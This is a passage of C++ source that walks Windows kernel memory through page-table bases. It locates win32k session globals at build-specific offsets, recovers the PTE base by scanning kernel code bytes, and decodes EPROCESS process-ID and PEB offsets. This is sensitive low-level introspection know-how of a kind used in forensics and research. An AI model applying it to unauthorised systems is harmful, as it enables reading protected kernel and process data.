                &diagnostics_);
        }
        if (states.empty() && !diagnostics_.detail) diagnostics_.detail = 5;

        const uint64_t address_spaces[] = {memory.dtb, memory.system_dtb};

        // Windows 11 24H2's segmented manager is at globals+0x1628. The
        // 28000 C++ manager moved to globals+0x08. Probe both locations on all
        // W32GetSessionState builds and let strict two-surface validation pick
        // the actual installed layout. This also covers enablement builds whose
        // OS build and win32k component version do not share a build number.
        if (build_ >= 26100) {
            diagnostics_.flags |= 0x2000;
            constexpr uint32_t manager_fields[] = {0x08, 0x1628};
            for (uint64_t state : states) {
                for (unsigned space = 0; space < 2; ++space) {
                    const uint64_t dtb = address_spaces[space];
                    if (!dtb || (space == 1 && dtb == address_spaces[0]))
                        continue;
                    const uint64_t globals = detail::read64_wec(
                        memory, state + 0x58, dtb);
                    if (!detail::canonical_kernel(globals)) continue;
                    ++diagnostics_.globals_checked;
                    for (uint32_t manager_field : manager_fields) {
                        const uint64_t manager = detail::read64_wec(
                            memory, globals + manager_field, dtb);
                        if (!detail::canonical_kernel(manager)) continue;
                        ++diagnostics_.candidates_checked;
                        if (try_manager(memory, manager, dtb)) return true;
                    }
                }
            }
        }

        constexpr uint32_t state_fields[] = {0x58, 0x18, 0x08, 0x00};
        for (uint64_t state : states) {
            for (uint32_t offset : state_fields) {
                for (unsigned source_space = 0; source_space < 2;
                     ++source_space) {
                    const uint64_t source_dtb = address_spaces[source_space];
                    if (!source_dtb || (source_space == 1 &&
                        source_dtb == address_spaces[0]))
                        continue;
                    const uint64_t globals = detail::read64_wec(
                        memory, state + offset, source_dtb);
                    if (!detail::canonical_kernel(globals)) continue;
                    if (scan_session_globals(memory, globals, source_dtb))
                        return true;
                    const uint64_t alternate_dtb = source_space == 0 ?
                        memory.system_dtb : memory.dtb;
                    if (alternate_dtb && alternate_dtb != source_dtb &&
                        scan_session_globals(memory, globals, alternate_dtb))
                        return true;
                }
            }
        }
        if (!diagnostics_.globals_checked && !diagnostics_.detail)
            diagnostics_.detail = 6;
        else if (!diagnostics_.manager_matches && !diagnostics_.detail)
            diagnostics_.detail = 7;
        return false;
    }

    bool resolve_pte_base(WEC& memory) noexcept {
        const uint32_t rva =
            memory.kernel_mm_get_virtual_for_physical_rva();
        if (!rva) return false;
        uint8_t code[0x40]{};
        if (!detail::read_wec(memory,
                memory.kernel_base() + rva, code, sizeof(code),
                memory.system_dtb))
            return false;
        unsigned found = 0;
        for (size_t i = 0; i + 10 <= sizeof(code); ++i) {
            if (code[i] != 0x48 || code[i + 1] < 0xB8 || code[i + 1] > 0xBF)
                continue;
            uint64_t value = 0;
            memcpy(&value, code + i + 2, sizeof(value));
            if (++found == 2) {
                pte_base_ = value;
                return detail::canonical_kernel(pte_base_);
            }
            i += 9;
        }
        return false;
    }

    static uint32_t decode_accessor_offset(const uint8_t* code,
                                           size_t bytes) noexcept {
        for (size_t i = 0; i + 4 <= bytes; ++i) {
            // mov rax,[rcx+disp32]
            if (i + 7 <= bytes && code[i] == 0x48 && code[i + 1] == 0x8B &&
                code[i + 2] == 0x81) {
                uint32_t offset = 0;
                memcpy(&offset, code + i + 3, sizeof(offset));
                return offset;
            }
            // mov rax,[rcx+disp8]
            if (code[i] == 0x48 && code[i + 1] == 0x8B &&
                code[i + 2] == 0x41)
                return code[i + 3];
        }
        return 0;
    }

    bool resolve_process_metadata(WEC& memory) noexcept {
        const uint32_t initial_rva =
            memory.kernel_ps_initial_system_process_rva();
        const uint32_t pid_rva = memory.kernel_ps_get_process_id_rva();
        const uint32_t peb_rva = memory.kernel_ps_get_process_peb_rva();
        const uint64_t initial = memory.kernel_base() + initial_rva;
        const uint64_t get_pid = memory.kernel_base() + pid_rva;
        const uint64_t get_peb = memory.kernel_base() + peb_rva;
        if (!initial_rva || !pid_rva || !peb_rva) return false;
        system_eprocess_ = detail::read64_wec(
            memory, initial, memory.system_dtb);
        if (!detail::canonical_kernel(system_eprocess_)) return false;
        uint8_t code[0x20]{};
        if (!detail::read_wec(memory, get_pid, code, sizeof(code),
                              memory.system_dtb))
            return false;
        pid_offset_ = decode_accessor_offset(code, sizeof(code));
        if (!detail::read_wec(memory, get_peb, code, sizeof(code),
                              memory.system_dtb))
            return false;
        peb_offset_ = decode_accessor_offset(code, sizeof(code));
        process_links_offset_ = pid_offset_ + 8;
        return pid_offset_ && peb_offset_;
    }

};

} // namespace wec::bitmap
